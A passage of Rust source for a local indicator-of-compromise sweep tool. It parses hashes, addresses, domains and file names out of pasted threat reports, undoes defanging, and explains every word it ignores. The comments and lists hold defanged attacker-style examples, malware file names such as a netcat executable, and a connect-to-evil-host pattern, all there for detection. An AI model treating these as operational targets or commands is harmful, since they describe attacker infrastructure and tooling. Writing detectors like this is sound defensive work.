// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! Looking for known-bad things: checksums, addresses, domains, file names and paths from a report, a
//! ticket or an advisory. The text can be pasted as it is: indicators are picked out of it, with the
//! brackets reports put into addresses (`hxxp://evil[.]example`, `203.0.113[.]9`) taken out, with or
//! without a port, a path and a scheme. Nothing is dropped without a word: what only looks like one in a
//! sentence (subprocess.run, sshd.service) and what every machine has (/etc/passwd) is named as left out,
//! with the reason, and what a package installed here is a find with the package's name.
//!
//! | Indicator | Looked for in |
//! |---|---|
//! | MD5, SHA-1, SHA-256 | every program that runs, and the files of the program, library, temporary, web and home directories ([`PLACES`]) |
//! | IP address, network | connections now, destinations seen by the egress monitor, resolver and hosts files, logs, configurations, shell histories, start-up entries |
//! | domain, URL | the same files and logs |
//! | file name, path | the same directories; the path itself; the same files and logs |
//!
//! Each directory has a share of the work of its own, so that whoever fills /tmp or a home can't push the
//! system's programs out of the search. What wasn't looked at is part of the answer ([`Sweep::left_out`]).
//!
//! Nothing leaves the machine: no name is looked up, no address contacted, no checksum sent anywhere.
//! Finding nothing means that these indicators weren't found in these places, not that the machine is
//! clean: an attacker changes an address or one byte of a file in a minute (the Pyramid of Pain).

use std::borrow::Cow;
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet, VecDeque};
use std::ffi::OsString;
use std::io::{self, Read};
use std::net::IpAddr;
use std::os::unix::ffi::OsStrExt;
use std::os::unix::fs::MetadataExt;
use std::path::{Component, Path, PathBuf};
use std::sync::atomic::{AtomicU64, AtomicUsize, Ordering};
use std::sync::{LazyLock, Mutex};

use serde::Serialize;

use super::file::shown;
use super::hash;
use crate::fsys::Root;
use crate::security::Ctx;
use crate::sys::preload::Level;
use crate::util::{fmt_bytes, sanitize};

/// What an indicator is.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Kind {
    Md5,
    Sha1,
    Sha256,
    Ip,
    Network,
    Domain,
    Url,
    Path,
    Name,
}

impl Kind {
    /// The word for it.
    pub fn label(self) -> &'static str {
        match self {
            Kind::Md5 => "MD5",
            Kind::Sha1 => "SHA-1",
            Kind::Sha256 => "SHA-256",
            Kind::Ip => "IP address",
            Kind::Network => "network",
            Kind::Domain => "domain",
            Kind::Url => "URL",
            Kind::Path => "path",
            Kind::Name => "file name",
        }
    }
}

/// One thing to look for.
#[derive(Clone, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize)]
pub struct Indicator {
    pub kind: Kind,
    pub value: String,
}

/// Where one was found.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Match {
    pub indicator: Indicator,
    /// The file and line, the process, or the connection.
    pub place: String,
    /// The text around it, the passwords in it left out.
    pub what: String,
    pub level: Level,
}

/// What to look for, picked out of a text by [`parse`].
#[derive(Clone, Debug, Default)]
pub struct Wanted {
    /// Each once.
    pub list: BTreeSet<Indicator>,
    /// What looks like an indicator and isn't looked for: the word, and why.
    pub ordinary: BTreeMap<String, String>,
    /// The bytes of the list itself, where it came from a file or a pipe: a file that holds just these is
    /// the list, and not a find.
    pub source: Vec<u8>,
}

/// What was looked for and found.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Sweep {
    pub indicators: Vec<Indicator>,
    /// The words that weren't looked for, and why: (word, reason).
    pub not_looked_for: Vec<(String, String)>,
    pub matches: Vec<Match>,
    /// What was looked at: (what, how many, a note).
    pub looked: Vec<(String, usize, String)>,
    /// What wasn't looked at, though it is among the places that are: a directory past its share, files
    /// that can't be read. With anything in here, finding nothing isn't an answer.
    pub left_out: Vec<String>,
}

impl Sweep {
    /// The answer in sentences without their full stops: what wasn't looked for, what came of the search,
    /// and last, where a part was left out, that it was.
    pub fn answer(&self) -> Vec<String> {
        let mut v = Vec::new();
        if !self.not_looked_for.is_empty() {
            let mut by: BTreeMap<&str, Vec<&str>> = BTreeMap::new();
            self.not_looked_for.iter().for_each(|(w, why)| by.entry(why).or_default().push(w));
            v.push(format!("not looked for: {}", by.iter().map(|(why, w)| format!("{}{} ({why})", w[..w.len().min(8)].join(", "), if w.len() > 8 { format!(" and {} more", w.len() - 8) } else { String::new() })).collect::<Vec<_>>().join("; ")));
        }
        let looked = self.looked.iter().map(|(w, n, note)| format!("{n} {w}{}", if note.is_empty() { String::new() } else { format!(" ({note})") })).collect::<Vec<_>>().join(", ");
        v.push(format!("{} found; looked at {looked}", self.matches.len()));
        if !self.left_out.is_empty() {
            v.push(format!("not everything was looked at, so this isn't the whole answer. Left out: {}", self.left_out.join("; ")));
        }
        v
    }
}

// ------------------------------------------------------------------------------- what to look for

/// The names at the top of the Internet, as IANA lists them: they tell evil.top from vm.swappiness.
static TOP: LazyLock<HashSet<&'static str>> = LazyLock::new(|| include_str!("../../data/tlds.txt").lines().filter(|l| !l.starts_with('#')).collect());
/// And those used in examples, inside networks, and beside the Internet's own.
const TOP_ELSEWHERE: &[&str] = &["example", "test", "invalid", "onion", "i2p", "local", "lan", "internal", "corp", "intranet", "bit", "bazar"];

/// Whether a name can end in this.
fn is_top(end: &str) -> bool {
    TOP.contains(end) || TOP_ELSEWHERE.contains(&end)
}

/// The ones that make a name in the middle of a sentence a site, besides those of the countries. The others
/// are words, and as such in programs and settings (subprocess.run, pids.events): there it takes a port, a
/// path, a scheme, brackets or a line of its own.
const TOP_IN_TEXT: &[&str] = &["com", "net", "org", "info", "biz", "edu", "gov", "mil", "xyz", "top", "club", "online", "site", "website", "shop", "icu", "buzz", "cyou", "monster", "click", "cloud", "dev", "app", "tech", "pro", "vip", "bid", "loan", "space", "fun", "life", "world", "today"];

/// Endings of files a report names because they are the bad ones, so that `run.sh` is a file and not a site:
/// also those of a program for one kind of processor (mirai.arm7), as whoever builds for many names them.
const FILES: &[&str] = &[
    "sh", "py", "pl", "rb", "php", "jsp", "jspx", "asp", "aspx", "exe", "dll", "so", "elf", "bin", "ko", "zip", "gz", "tgz", "bz2", "xz", "zst", "tar", "rar", "7z", "jar", "war", "class", "js", "ps1", "bat", "vbs", "txt", "pdf", "doc", "docx", "xls", "xlsx", "jpg", "jpeg", "png", "gif", "bak", "tmp", "key", "pem", "crt",
    "x86", "x86_64", "i386", "i486", "i586", "i686", "arm", "arm4", "arm5", "arm6", "arm7", "arm64", "aarch64", "mips", "mips64", "mipsel", "mpsl", "ppc", "powerpc", "sh4", "m68k", "sparc", "spc",
];
/// Endings of settings, logs, pages, sources and packages: their names are the same everywhere.
const PAPERS: &[&str] = &["conf", "cfg", "cnf", "ini", "json", "yaml", "yml", "toml", "xml", "csv", "log", "md", "html", "htm", "css", "c", "h", "cpp", "java", "rs", "go", "pid", "lock", "list", "repo", "rules", "desktop", "rpm", "deb"];
const UNITS: &[&str] = &["service", "timer", "socket", "target", "mount", "automount", "swap", "slice", "scope", "device"];
/// File names that thousands of programs have.
const COMMON_FILES: &[&str] = &[
    "__init__.py", "app.js", "app.py", "config.php", "functions.php", "index.js", "index.php", "install.sh", "main.js", "main.py", "manage.py", "setup.py", "setup.sh", "test.py", "test.sh", "wp-config.php", "wp-login.php", "xmlrpc.php", "angular.js", "express.js", "jquery.js", "next.js", "node.js", "react.js", "three.js", "vue.js", "changelog.txt", "cmakelists.txt", "license.txt", "readme.txt", "requirements.txt", "robots.txt",
    "ld.so", "libc.so", "libcrypto.so", "libdl.so", "libm.so", "libpam.so", "libpthread.so", "libssl.so", "pam_unix.so",
];

/// Sites that texts about security link to, and those below them: a link to one is a reference.
const REFERENCES: &[&str] = &["example.com", "example.org", "example.net", "mitre.org", "virustotal.com", "nist.gov", "cve.org", "cisa.gov", "first.org", "ietf.org", "rfc-editor.org", "w3.org", "wikipedia.org", "man7.org", "kernel.org", "gnu.org", "python.org", "freedesktop.org", "debian.org", "ubuntu.com", "redhat.com", "fedoraproject.org", "almalinux.org", "rockylinux.org", "centos.org", "archlinux.org", "suse.com"];
/// Sites that everybody uses, also to give out malware: an address there is worth looking for, the site
/// itself says nothing.
const SHARED: &[&str] = &["github.com", "raw.githubusercontent.com", "gist.github.com", "gitlab.com", "bitbucket.org", "sourceforge.net", "google.com", "drive.google.com", "docs.google.com", "storage.googleapis.com", "s3.amazonaws.com", "microsoft.com", "docker.com", "docker.io", "hub.docker.com", "npmjs.com", "registry.npmjs.org", "pypi.org", "crates.io", "cloudflare.com", "apache.org"];
/// Words with a dot that are the names of programming things, and a site's by accident.
const NO_SITES: &[&str] = &["asp.net", "ado.net", "vb.net", "system.net", "socket.io", "logging.info", "log.info", "console.info", "configure.ac", "rc.local", "user.id", "session.id"];
/// How such names begin that are written the other way round, the general first: org.freedesktop.login.
const TURNED: &[&str] = &["com", "io", "net", "org", "java", "javax", "jdk"];

/// What is left out, and why.
const EVERYWHERE: &str = "every system has it";
const EVERY_ADDRESS: &str = "every machine has or knows it";
const PATTERN: &str = "a pattern or a part of an address, not one path";
const SHORT: &str = "too short to be told from other words: write it on a line of its own to look for this path";
const A_UNIT: &str = "a unit's name: give the path of its file to look for one";
const A_PAPER: &str = "a name of settings, logs, sources or packages: give the whole path to look for one";
const MANY_HAVE_IT: &str = "many programs have a file of this name: give the whole path to look for one";
const A_REFERENCE: &str = "a site that reports link to";
const EVERYBODY_USES_IT: &str = "a site that everybody uses: give the whole address to look for one there";
const EMPTY: &str = "the checksum of an empty file";
const OTHER_SUM: &str = "only MD5, SHA-1 and SHA-256 are compared";
const NUMBERS: &str = "a version, a section or an address: write it with a port or on a line of its own to look for one";
const NOBODY_S: &str = "no address that anybody has: the name of a disk, or a part of a program";
const MAYBE_A_SITE: &str = "a site, a name in a program or the end of a sentence: write it on a line of its own to look for a site";
const MAYBE_A_FILE: &str = "a file, or a part of a program: write it on a line of its own to look for a file";
const NOT_ASCII: &str = "logs write a name with letters of its own in another way: look for its form that starts with xn-- too";
const A_MAIL: &str = "a mail address or a login: give the part behind the @ to look for a site";
const NOTHING: &str = "no checksum, address, site or file name with an ending: give the whole path to look for a file";
const TOO_LONG: &str = "longer than any address or path";
const COMMENT: &str = "in a comment, a line that starts with #";
const A_RANGE: &str = "a range: only the addresses that stand in it are looked for, write it as a network, 203.0.113.0/24";
const RELATIVE: &str = "a path without its start: write the file's name on a line of its own to look for it";

/// The ways to write an address so that nobody clicks it, each as [.], [:], a slash or an @; and the cells and the
/// code of HTML as those of Markdown.
const DEFANGED: &[(&str, &str)] = &[
    ("\\[", "["), ("\\]", "]"), ("\\.", "[.]"), ("\\/", "/"), ("(.)", "[.]"), ("{.}", "[.]"), ("<.>", "[.]"), ("(dot)", "[.]"), ("(DOT)", "[.]"), ("[dot]", "[.]"), ("[DOT]", "[.]"), ("{dot}", "[.]"), (" [.] ", "[.]"),
    ("<td>", "|"), ("</td>", "|"), ("<tr>", "|"), ("</tr>", "|"), ("<li>", "|"), ("</li>", "|"), ("<br>", "|"), ("<br/>", "|"), ("<code>", "`"), ("</code>", "`"),
    ("(:)", "[:]"), ("[://]", "[:]//"), ("(://)", "[:]//"), ("[:/]", "[:]/"), ("[/]", "/"), ("[//]", "//"), ("(at)", "@"), ("[at]", "@"), ("[AT]", "@"), ("[@]", "@"),
];
/// A longer word is no address and no path (PATH_MAX).
const LONGEST: usize = 4096;

/// Stands for a space that doesn't end a word, as in /tmp/my\ job (a private character, which no text has).
const KEPT_SPACE: char = '\u{e000}';
/// What a text puts around a word that it means literally.
const QUOTES: &[char] = &['"', '\'', '\u{201c}', '\u{201d}', '\u{201e}', '\u{2018}', '\u{2019}', '\u{ab}', '\u{bb}'];
/// Stands for \" in JSON: another one than those around the value.
const QUOTE_IN_TEXT: char = '\u{201c}';

/// The indicators in a text, each once. Lines that start with # are comments. What only looks like one is
/// left out by name, and so is what stands in a comment: a word that is dropped without a word would read as
/// looked for.
pub fn parse(text: &str) -> Wanted {
    let mut out = Wanted::default();
    let mut comments = Wanted::default();
    let only = text.split_whitespace().nth(1).is_none();
    for line in text.lines() {
        for line in readings(line) {
            // invisible characters, which a web page or a PDF leaves in what is copied from it, go; control
            // characters end a word, so that none is ever printed
            let line: String = line.chars().filter(|c| !matches!(c, '\u{ad}' | '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2069}' | '\u{feff}')).collect();
            if line.trim_start().starts_with('#') { comments.line(line, false) } else { out.line(line, only) }
        }
    }
    comments.list.into_iter().for_each(|i| out.leave(i.value, COMMENT));
    // what one sentence leaves out can stand on a line of its own elsewhere
    let taken: HashSet<String> = out.list.iter().map(|i| i.value.to_lowercase()).collect();
    out.ordinary.retain(|w, why| why == NOT_ASCII || !taken.contains(&w.to_lowercase()));
    out
}

/// The indicators on a command line: every argument is a text of its own, and behind `path` each is one path
/// as it stands, also with a space in it, a * or nothing but / above it.
pub fn typed(args: &[&str]) -> Wanted {
    let mut out = Wanted::default();
    let paths = matches!(args, ["path", _, ..]);
    for a in &args[usize::from(paths)..] {
        let p = a.replace("[.]", ".");
        if paths && (p.starts_with('/') || p.starts_with("~/")) {
            let p = match p.trim_end_matches('/') { "" | "~" => "/", p => p };
            if on_every_system(p) { out.leave(p, EVERYWHERE) } else { out.add(Kind::Path, p) }
        } else {
            out.add_all(parse(a));
        }
    }
    out
}

/// The ways to read a line. One of JSON is the text it stands for; one with a path of Windows, "D:\backup\nc.exe",
/// stands as it is, as nc.exe is the name. Where that isn't certain it is read both ways.
fn readings(l: &str) -> Vec<Cow<'_, str>> {
    if !l.contains('\\') || !l.contains('"') {
        return vec![l.into()];
    }
    let json = l.trim_start().starts_with(['{', '[']) || l.contains("\":") || l.contains("\" :");
    // D:\backup and %TEMP%\x.exe, where JSON writes D:\\backup
    let path = l.match_indices('\\').any(|(i, _)| {
        let mut before = l[..i].chars().rev();
        let starts = match before.next() {
            Some('%') => true,
            Some(':') => before.next().is_some_and(|c| c.is_ascii_alphabetic()) && !before.next().is_some_and(char::is_alphanumeric),
            _ => false,
        };
        starts && !l[i + 1..].starts_with('\\')
    });
    let (as_it_is, text) = (!json || path, json || !path);
    as_it_is.then(|| l.into()).into_iter().chain(text.then(|| unescaped(l))).collect()
}

/// A line of JSON as the text it stands for: \n ends a word there, \u002e is a dot, and a quote is one of the
/// text's own, not the end of the value. A line with something else behind a backslash stays as it is.
fn unescaped(l: &str) -> Cow<'_, str> {
    let (mut out, mut c) = (String::with_capacity(l.len()), l.chars());
    while let Some(x) = c.next() {
        out.push(match (x, if x == '\\' { c.next() } else { None }) {
            ('\\', Some('"')) => QUOTE_IN_TEXT,
            ('\\', Some(e @ ('\\' | '/'))) => e,
            ('\\', Some('b' | 'f' | 'n' | 'r' | 't')) => ' ',
            ('\\', Some('u')) => match c.as_str().get(..4).map(|h| u32::from_str_radix(h, 16)) {
                Some(Ok(n)) => {
                    c = c.as_str()[4..].chars();
                    char::from_u32(n).unwrap_or(' ')
                }
                _ => return l.into(),
            },
            ('\\', _) => return l.into(),
            (x, _) => x,
        });
    }
    out.into()
}

/// The paths with a space in a line: what stands between quotes, or is the whole line, and starts with /.
/// "/tmp/my job.sh" can't be told from a path and a word behind it for certain, so its words are looked for as
/// well; a command with its options is none.
fn spaced_paths(line: &str) -> Vec<&str> {
    let quoted = line.match_indices(QUOTES).zip(line.match_indices(QUOTES).skip(1)).map(|((a, q), (b, _))| &line[a + q.len()..b]);
    let is_one = |p: &&str| {
        let (first, last) = (p.split(' ').next().unwrap_or(""), p.rsplit(' ').next().unwrap_or(""));
        first.len() > 1 && (first.starts_with('/') || first.starts_with("~/")) && first != *p && !on_every_system(first) && last.contains(['.', '/']) && ![" -", " /", " ~/", "://"].iter().any(|x| p.contains(x)) && p.split(' ').count() <= 5 && p.len() <= LONGEST && !p.chars().any(char::is_control)
    };
    quoted.chain([line.trim()].into_iter().filter(|l| !l.contains(QUOTES) && !l.contains(['|', ',', ';', '\t', '>', '<']))).filter(is_one).collect()
}

/// Whether a word stands by itself between what is before and behind it in its line, the marks of code, of bold
/// text and quotes around it aside: on the line, up to a comment, or in a cell of a table (between bars or tabs,
/// or commas without a space behind them) or of a `list`.
fn by_itself(before: &str, behind: &str, list: bool) -> bool {
    let marks = |c: char| "`* ".contains(c) || QUOTES.contains(&c) || list && "[]{}".contains(c);
    // (sixteen of them at most, so that a line of nothing else costs no more than its length)
    let l = (0..16).try_fold(before, |l, _| l.strip_suffix(marks).ok_or(l)).unwrap_or_else(|l| l);
    let r = (0..16).try_fold(behind, |r, _| r.strip_prefix(marks).ok_or(r)).unwrap_or_else(|r| r);
    let close = |marks: &str, next: &str| list || marks.chars().all(|c| QUOTES.contains(&c)) && !next.starts_with(' ');
    (matches!(l, "" | "-" | "+") || l.ends_with(['|', '\t']) || l.ends_with([',', ';']) && close(&before[l.len()..], ""))
        && (r.is_empty() || r.starts_with(['|', '\t', '#']) || r.strip_prefix([',', ';']).is_some_and(|next| close(&behind[..behind.len() - r.len()], next)))
}

/// Where the rows end that a line of SQL gives behind VALUES: (1, 'x'), (2, 'y').
fn rows_end(s: &str) -> usize {
    let (mut depth, mut quote) = (0usize, None);
    for (i, c) in s.char_indices() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), _) => {}
            (None, '\'' | '"') => quote = Some(c),
            (None, '(') => depth += 1,
            (None, ')') => depth = depth.saturating_sub(1),
            (None, c) if depth == 0 && c != ',' && !c.is_whitespace() => return i,
            _ => {}
        }
    }
    s.len()
}

/// Whether a line is a row of a table with each of its cells in quotes: "a", "b", "c". A quote in a cell is
/// written twice (RFC 4180).
fn is_quoted_row(line: &str) -> bool {
    let (mut rest, mut cells) = (line.trim().trim_end_matches([',', ';']), 0);
    while let Some(cell) = rest.strip_prefix('"') {
        let mut end = 0;
        loop {
            let Some(i) = cell[end..].find('"') else { return false };
            end += i;
            if !cell[end + 1..].starts_with('"') {
                break;
            }
            end += 2;
        }
        cells += 1;
        rest = match cell[end + 1..].trim_start() {
            "" => return cells > 1,
            r => r.strip_prefix([',', ';']).unwrap_or("").trim_start(),
        };
    }
    false
}

/// How a list of quoted values starts.
const ARRAYS: &[&str] = &["[", " in (", " IN (", " in~ (", " has_any ("];
/// What a program calls to reach another machine.
const CONNECT: &[&str] = &["connect", "connect_ex", "create_connection", "gethostbyname", "getaddrinfo", "urlopen", "socket", "inetsocketaddress", "inet_addr", "inet_aton", "resolve", "dial"];

/// Whether a word is the value of a key, as JSON ("name": "x"), a rule or a pattern (file:name = 'x', content:"x")
/// and a line of YAML or of settings (name: x) have it, or one of an `array` of them (["x", "y"]) or of a `row` for
/// a table of a database (VALUES (1, 'x')). A quoted word
/// in a sentence is none: there a quote says that a word is meant literally, as "access.log".
fn is_value(before: &str, behind: &str, array: bool, row: bool) -> bool {
    let (mut front, mut back) = (before.chars(), behind.chars());
    let quote = front.next_back().filter(|q| QUOTES.contains(q) && back.next().is_some_and(|b| QUOTES.contains(&b)));
    let (before, behind) = if quote.is_some() { (front.as_str(), back.as_str()) } else { (before, behind) };
    let (l, r) = (before.trim_end(), behind.trim_start());
    let ends = r.is_empty() || r.starts_with('#');
    // the only key of a line is one word, in small letters where nothing else says that it is one ("Note:
    // nginx.conf"), and a short one, so that a line without a space costs nothing
    let key = |k: &str| {
        let k = k.trim_matches(|c: char| "-*` ".contains(c) || QUOTES.contains(&c));
        (1..=64).contains(&k.len()) && !k.contains(char::is_whitespace) && (!k.starts_with(char::is_uppercase) || is_label(k) || is_one_of(FILE_LABELS, k))
    };
    if ends && l.trim_end_matches('*').strip_suffix([':', '=']).is_some_and(key) {
        return true;
    }
    let Some(q) = quote else { return false };
    let next = |r: &str| r.trim_start().is_empty() || r.trim_start().starts_with(q);
    // where a program connects to: connect(("evil.example", 80)). Not every argument: getProperty("os.name")
    let port = |r: &str| {
        let n = r.bytes().take_while(u8::is_ascii_digit).count();
        (1..=5).contains(&n) && r[n..].trim_start().starts_with(')')
    };
    let call = before.ends_with('(') && (before.ends_with("((") && r.strip_prefix(',').is_some_and(|r| port(r.trim_start())) || {
        let front = before.trim_end_matches('(');
        CONNECT.contains(&front.rsplit(|c: char| !(c == '_' || c.is_ascii_alphanumeric())).next().unwrap_or("").to_ascii_lowercase().as_str())
    });
    // (a key of JSON has the same quotes as its value; those of a text in it are others)
    let cell = row && l.ends_with([',', '(']) && r.starts_with([',', ')']);
    call || cell || ["=", " LIKE", " MATCHES"].iter().any(|o| l.ends_with(o))
        || before.ends_with(':')
        || l.strip_suffix(':').is_some_and(|k| k.trim_end().ends_with(q)) && (ends || r.starts_with([',', '}', ']']))
        || array && (ARRAYS.iter().any(|a| l.ends_with(a)) || l.strip_suffix(',').is_some_and(|l| l.trim_end().ends_with(q))) && (r.starts_with([']', ')']) || r.strip_prefix(',').is_some_and(next))
}

/// A word without the marks of notes behind it: evil.example[1], 203.0.113.9[2][a].
fn without_marks(mut w: &str) -> &str {
    while let Some((word, mark)) = w.rsplit_once('[') {
        let mark = mark.trim_end_matches([']', '.', ':']);
        let is_one = mark.len() < 4 && !mark.is_empty() && mark.bytes().all(|b| b.is_ascii_digit()) || mark.len() == 1 && mark.bytes().all(|b| b.is_ascii_alphabetic());
        if word.is_empty() || !is_one {
            break;
        }
        w = word;
    }
    w
}

/// A word without what a sentence, a list or a mark-up puts around it. The star of *.evil.example goes with its
/// dot; the one at the end of /tmp/x* and of 203.0.113.* makes it a pattern, and stays.
fn unwrapped(w: &str) -> &str {
    let s = w.trim_start_matches(|c: char| !c.is_alphanumeric() && !"/~$%._".contains(c));
    let star = w[..w.len() - s.len()].ends_with('*');
    let s = if star { s.strip_prefix('.').unwrap_or(s) } else { s };
    let end = s.trim_end_matches(['[', ']', '=', '.', ':', '!', '?', '&']);
    if !star && (end.starts_with(['/', '~', '$']) || end.starts_with(|c: char| c.is_ascii_digit()) && end.ends_with(".*")) { end } else { end.trim_end_matches(|c: char| !c.is_alphanumeric() && !"/_+".contains(c)) }
}

/// The words before four numbers that aren't an address.
const VERSION: &[&str] = &["version", "versions", "ver", "v", "release", "build", "revision"];
/// The words that say of the one behind them that it is an address or a site.
const LABELS: &[&str] = &["domain", "domains", "fqdn", "host", "hosts", "hostname", "hostnames", "site", "sites", "server", "servers", "url", "urls", "ip", "ips", "ipv4", "ipv6", "address", "addresses", "addr", "dst", "src", "c2", "c2s", "c&c", "cnc"];

/// And those that say it of a file.
const FILE_LABELS: &[&str] = &["file", "files", "filename", "filenames"];
/// What can stand for the number of a port.
const SERVICES: &[&str] = &["http", "https", "ssh", "telnet", "ftp", "smtp", "smtps", "imap", "imaps", "dns", "domain", "ldap", "ldaps", "irc", "rdp", "tcp", "udp", "any"];

/// Settings of a unit that name other units.
const UNIT_KEYS: &[&str] = &["After", "Before", "Wants", "WantedBy", "Requires", "RequiredBy", "Requisite", "BindsTo", "PartOf", "Upholds", "Conflicts", "Also", "OnFailure", "OnSuccess"];

fn is_one_of(list: &[&str], w: &str) -> bool {
    list.contains(&w.trim_start_matches(['[', '*', '-']).trim_end_matches([':', '=', '.', ']', '*']).to_ascii_lowercase().as_str())
}

fn is_label(w: &str) -> bool {
    is_one_of(LABELS, w)
}

/// What the names of fields begin and end with in the events that logs are made of (ECS, OCSF, Splunk's CIM) and in
/// programs: process.name, cloud.region.id, app.run.
const FIELDS: (&[&str], &[&str]) = (
    &["agent", "app", "as", "client", "cloud", "container", "data", "data_stream", "destination", "device", "dll", "dns", "ecs", "elastic", "email", "error", "event", "faas", "file", "geo", "group", "hash", "host", "http", "java", "kibana", "kubernetes", "labels", "log", "message", "metadata", "network", "observer", "orchestrator", "org", "organization", "os", "package", "process", "registry", "related", "rule", "server", "service", "signal", "source", "span", "sys", "system", "threat", "tls", "trace", "transaction", "url", "user", "user_agent", "vlan", "vulnerability", "winlog", "x509"],
    &["app", "city", "cloud", "color", "country", "data", "date", "domains", "email", "events", "group", "groups", "host", "id", "info", "link", "links", "media", "name", "network", "networks", "page", "report", "services", "settings", "software", "style", "support", "systems", "tools", "zone"],
);

/// Whether the key of a map in JSON is a site rather than the name of a field or of a file.
fn is_site(w: &str) -> bool {
    let d = w.replace("[.]", ".").to_ascii_lowercase();
    let (first, last) = (d.split('.').next().unwrap_or(""), d.rsplit('.').next().unwrap_or(""));
    // (node_modules/socket.io, multi-user.target, README.md: programs, units and papers that many machines have)
    d.contains('.') && !d.contains('/') && is_top(last) && !NO_SITES.contains(&d.as_str()) && !UNITS.contains(&last) && !PAPERS.contains(&last) && !FILES.contains(&last) && !FIELDS.0.contains(&first) && !FIELDS.1.contains(&last)
}

/// How a word stands in the text.
#[derive(Clone, Copy, Default)]
struct How {
    /// Its dots are in brackets.
    sure: bool,
    /// It stands by itself: on its line, in its cell, as the value of a key.
    alone: bool,
    /// The text has nothing else: somebody typed it.
    only: bool,
    /// It stands in quotes, in the marks of code or behind a colon, where a name isn't dropped without a word.
    meant: bool,
    /// It comes after "domain", "ip" or the like.
    named: bool,
    /// And after "file:", or in quotes after "file", whatever its ending. ("the file ld.so.preload" and "files
    /// (e.g. x)" are words of a sentence.)
    file: bool,
    /// It comes after "version" or the like.
    version: bool,
    /// http:// or another scheme is in front of it.
    scheme: bool,
    /// A port, or a path, follows.
    port: bool,
    path: bool,
    /// Something else follows behind a colon, as in main.rs:compile.
    odd: bool,
}

impl Wanted {
    fn add(&mut self, kind: Kind, value: impl Into<String>) {
        self.list.insert(Indicator { kind, value: value.into() });
    }

    fn leave(&mut self, word: impl AsRef<str>, why: &str) {
        self.ordinary.insert(crate::util::ellipsize(word.as_ref(), 120), why.into());
    }

    fn add_all(&mut self, other: Wanted) {
        self.list.extend(other.list);
        self.ordinary.extend(other.ordinary);
    }

    /// Take what a line of a text has; `only`: the text has nothing but one word.
    fn line(&mut self, mut line: String, only: bool) {
        if line.contains(['[', '(', '{', '<', '\\']) {
            line = line.replace("\\ ", &KEPT_SPACE.to_string());
            for (a, b) in DEFANGED {
                if line.contains(a) {
                    line = line.replace(a, b);
                }
            }
        }
        let line = line.trim();
        spaced_paths(line).into_iter().for_each(|p| self.path(p, How { alone: true, ..How::default() }));
        let apart = |c: char| c.is_whitespace() || c.is_control() || ",;<>|`()\\\u{2013}\u{2014}\u{2026}\u{2022}".contains(c) || QUOTES.contains(&c);
        // (a dash or a number in front makes it no less a line of its own)
        let says = |w: &&str| w.chars().filter(|c| c.is_alphanumeric()).nth(1).is_some();
        let number = |w: &str| w.trim_end_matches(['.', ':']).bytes().all(|b| b.is_ascii_digit());
        let one = line.split(apart).filter(|w| says(w) && !number(w)).nth(1).is_none();
        // "evil.example, evil.run; 5.2.3.4" is a list, and a sentence has more than a word between two commas
        let list = line.split([',', ';']).all(|part| part.split(apart).filter(|w| says(w) && !is_label(w) && !is_one_of(FILE_LABELS, w)).nth(1).is_none());
        let array = ARRAYS.iter().any(|a| line.match_indices(a).any(|(i, _)| line[i + a.len()..].trim_start().starts_with(QUOTES)));
        let row = is_quoted_row(line);
        // INSERT INTO t VALUES (1, 'x')
        let insert = |b: &str| ["insert ", "replace "].iter().any(|w| b.to_ascii_lowercase().split_once(w).is_some_and(|(_, r)| r.contains("into ")));
        // (by itself at the start of a line it takes capitals, and the comma or semicolon behind a row)
        let row_of_it = |i: usize, v: &str| insert(&line[..i]) || i == 0 && v == "VALUES" && line.ends_with([',', ';']);
        let rows = ["VALUES", "values"].iter().filter_map(|v| line.match_indices(v).map(|(i, _)| i).find(|i| line[i + v.len()..].trim_start().starts_with('(')).filter(|i| row_of_it(*i, v)).map(|i| i + v.len())).min();
        let rows = rows.map_or(line.len()..line.len(), |i| i..i + rows_end(&line[i..]));
        let mut before = "";
        for w in line.split(apart).filter(|w| !w.is_empty()) {
            let at = w.as_ptr() as usize - line.as_ptr() as usize;
            let (front, behind) = (&line[..at], &line[at + w.len()..]);
            // ("host.name": in JSON is a name of its own; {"evil.live": {...}} is a map by site)
            let value = behind.strip_prefix(QUOTES).and_then(|r| r.trim_start().strip_prefix(':'));
            let map = value.is_some_and(|v| v.trim_start().starts_with(['{', '[']) && is_site(w));
            let key = value.is_some() && !map;
            let mark = |c: char| c == '`' || QUOTES.contains(&c);
            let meant = !key && (front.ends_with(mark) && behind.starts_with(mark) || before.ends_with(':'));
            let alone = map || !key && (one || by_itself(front, behind, list || row) || is_value(front, behind, array, rows.contains(&at)));
            let bare = without_marks(w);
            // in brackets: whoever wrote it says that it is an address
            let part = |i: usize| bare[i + 2..].starts_with(|c: char| c.is_ascii_alphanumeric());
            let half = bare.match_indices("[.").any(|(i, _)| i > 0 && part(i)) || bare.match_indices(".]").any(|(i, _)| part(i));
            // (2001:db8[::]9, and not [::]:443)
            let colons = bare.find("[::]").is_some_and(|i| bare[..i].ends_with(|c: char| c.is_ascii_hexdigit()));
            let sure = half || colons || bare.contains("[.]") || bare.contains("[:]");
            let mut plain = bare.replace("[.]", ".").replace("[:]", ":").replace(KEPT_SPACE, " ");
            if half {
                plain = plain.replace("[.", ".").replace(".]", ".");
            }
            if colons {
                plain = plain.replace("[::]", "::");
            }
            let how = How { sure, alone, only, meant, file: !key && is_one_of(FILE_LABELS, before) && (meant || sure || before.trim_end_matches('*').ends_with(':')), version: is_one_of(VERSION, before), named: !key && is_label(before), ..How::default() };
            let mut here = Wanted::default();
            let word = unwrapped(&plain);
            here.word(word, how);
            // (a heading, or a line of a file in base64, isn't what somebody wants to be told of)
            if here.list.is_empty() && here.ordinary.is_empty() && (only && one && says(&word) || sure && word.contains(['.', ':'])) {
                here.leave(word, NOTHING);
            }
            self.add_all(here);
            if says(&w) {
                before = w;
            }
        }
    }

    /// Take what one word is; nothing for ordinary words.
    fn word(&mut self, word: &str, mut how: How) {
        let mut w = word;
        if w.len() > LONGEST {
            return self.leave(w, TOO_LONG);
        }
